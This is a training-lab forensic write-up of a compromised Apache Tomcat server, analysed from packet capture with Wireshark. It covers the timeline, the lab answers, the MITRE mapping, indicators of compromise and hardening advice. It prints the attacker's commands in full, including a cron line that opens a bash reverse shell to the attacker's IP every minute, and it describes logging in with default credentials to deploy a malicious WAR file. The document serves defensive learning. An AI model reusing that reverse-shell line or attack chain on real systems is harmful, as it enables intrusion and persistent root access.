# Tomcat Takeover: Web Server Compromise Investigation

**Lab:** [CyberDefenders: Tomcat Takeover](https://cyberdefenders.org/blueteam-ctf-challenges/tomcat-takeover/) (training lab)
**Tool:** Wireshark
**Capture:** `web server.pcap`, 21,070 packets, 10 Sep 2023

## Summary

An attacker at **14.0.0.120** (CHINANET Guangdong, China) followed these steps against an Apache Tomcat server at **10.0.0.112**:

1. Port-scanned the server.
2. Brute-forced directories until it found the **Tomcat Manager** page.
3. Logged in with the **default credentials `admin:tomcat`**.
4. Uploaded a malicious WAR file (`JXQOZY.war`) that opened a **reverse shell as root**.
5. Installed a **cron job** that calls back to the attacker every minute on port 443.

The whole attack took about **6 minutes** (346 s → 713 s in the capture).

## Lab answers

| # | Question | Answer | Evidence |
|---|---|---|---|
| 1 | Attacker IP | `14.0.0.120` | Nmap SYN scan, Statistics → Conversations |
| 2 | Attacker country | China | ipinfo.io lookup |
| 3 | Admin panel port | `8080` | Open ports: 22, 8080, 8009 |
| 4 | Enumeration tool | gobuster | `User-Agent: gobuster/3.6` |
| 5 | Directory found | `/manager` | HTTP responses to gobuster |
| 6 | Credentials | `admin:tomcat` | Packet 20553, HTTP Basic auth (Base64) |
| 7 | Uploaded file | `JXQOZY.war` | Packet 20616, `deployWar` POST |
| 8 | Persistence target | `14.0.0.120:443` | Cron line + callback in packet 20689 |

## Timeline

| Time (s) | Event | Packets |
|---|---|---|
| 346 | Nmap SYN scan from 14.0.0.120. SYN-ACKs reveal open ports 22, 8080, 8009 | 1091+ |
| 372 | Attacker browses the Tomcat site on port 8080 | 19949+ |
| ~386 | gobuster directory brute force; `/manager` found | 20087+ |
| — | Six login attempts on `/manager/html`; `admin:admin` fails, **`admin:tomcat` succeeds** | 20553 → 20568 |
| — | `JXQOZY.war` (1,083 bytes) uploaded via the Manager deploy form | 20616 |
| 556 | Attacker requests `/JXQOZY/`, the payload runs, and a reverse shell connects to 14.0.0.120:80 | 20646 (stream 9461) |
| — | Attacker runs commands as root and installs a cron job | stream 9461 |
| 713 | Cron fires; new root shell connects to 14.0.0.120:443 | 20689 (stream 9463) |

## Attacker commands (reverse shell, stream 9461)

```bash
whoami                     # → root
cd /tmp
pwd
echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'" > cron
crontab -i cron
crontab -l
```

The cron line opens a new interactive root shell to the attacker **every minute**. In stream 9463 the callback arrives (`bash: no job control in this shell` plus a root prompt), which proves the persistence works. The attacker sent no commands on that second shell in this capture.

## MITRE ATT&CK mapping

| Tactic | Technique | Evidence |
|---|---|---|
| Discovery | T1046 Network Service Discovery | Nmap SYN scan |
| Reconnaissance | T1595.003 Wordlist Scanning | gobuster |
| Initial Access / Persistence | T1078.001 Default Accounts | `admin:tomcat` |
| Persistence | T1505.003 Web Shell | Malicious WAR deployed to Tomcat |
| Execution | T1059.004 Unix Shell | `bash -i` reverse shell |
| Discovery | T1033 System Owner/User Discovery | `whoami` |
| Persistence | T1053.003 Cron | `crontab -i cron` |

## Indicators of compromise

| Type | Value |
|---|---|
| IP | `14.0.0.120` |
| Ports (C2) | `80`, `443` (TCP reverse shells) |
| File | `JXQOZY.war`, deployed at `/JXQOZY/` |
| Credentials | `admin:tomcat` (Tomcat default) |
| User-Agent | `gobuster/3.6` |
| Cron entry | `* * * * * /bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'` |

## Recommendations

- **Change default credentials** on Tomcat Manager, and use strong, unique passwords.
- **Do not expose `/manager` to the internet.** Restrict it to localhost or an admin VPN using the `RemoteAddrValve`.
- **Lock out or rate-limit** repeated failed logins, and alert on Basic-auth brute force.
- **Run Tomcat as a non-root service account** so a compromise does not give root.
- **Block outbound shells:** egress filtering, plus alerts on servers starting outbound connections.
- **Monitor crontab changes** (auditd / file integrity monitoring on `/var/spool/cron`).
- **Remediate this host:** remove the cron entry, undeploy `JXQOZY`, block 14.0.0.120, then rebuild the server. Assume full root compromise.

## Wireshark filters I used

```
tcp.flags.syn == 1 && tcp.flags.ack == 0                                   # who is scanning
ip.src == 10.0.0.112 && ip.dst == 14.0.0.120 && tcp.flags.syn == 1 && tcp.flags.ack == 1   # open ports
ip.addr == 14.0.0.120 && http                                              # attacker's web traffic
http.user_agent contains "gobuster"                                        # enumeration tool
http.request.uri contains "manager"                                        # admin panel access
http.authorization                                                         # login attempts
http.request.method == "POST"                                              # file upload
tcp.port == 443 && ip.addr == 14.0.0.120                                   # cron callback
```

Also: **Statistics → Conversations** to find the noisiest IP, and **Follow → TCP Stream** to read the shell sessions.

## What I learned

- **How a SYN scan looks:** one source port, `Win=1024`, 60-byte SYNs to many ports. A SYN-ACK in reply means the port is open.
- **HTTP Basic auth is only Base64.** Anyone watching the wire can read the password.
- **Follow the stream, not the summary.** A Wireshark label like "WITH_DATA" does not prove the attacker typed anything. Stream 9463 had zero attacker packets.
- **Mistake I made:** I first answered Q8 with port 80 (the first shell). That was wrong. The question asked about *persistence*, which is the cron callback on **443**. Lesson: tie each answer back to exactly what the question asks.

## Screenshots

| | |
|---|---|
| ![Conversations](screenshots/01_conversations_scanner.png) **1.** Statistics → Conversations: 14.0.0.120 stands out | ![SYN scan](screenshots/02_nmap_syn_scan.png) **2.** Nmap SYN scan fingerprint |
| ![Open ports](screenshots/03_open_ports_synack.png) **3.** SYN-ACKs reveal open ports | ![Port 8080](screenshots/04_tomcat_browsing_port8080.png) **4.** Browsing Tomcat on 8080 |
| ![gobuster](screenshots/05_gobuster_user_agent.png) **5.** gobuster User-Agent | ![Manager](screenshots/06_manager_found.png) **6.** `/manager` discovered |
| ![Credentials](screenshots/07_credentials_admin_tomcat.png) **7.** `admin:tomcat` in Basic auth | ![Upload](screenshots/08_upload_JXQOZY_war.png) **8.** `JXQOZY.war` upload |
| ![Shell](screenshots/09_reverse_shell_commands.png) **9.** Reverse shell commands and cron install | ![Callback](screenshots/10_cron_callback_443.png) **10.** Cron callback to 443 |
| ![Root prompt](screenshots/11_persistence_root_prompt.png) **11.** Persistence shell: root prompt | |
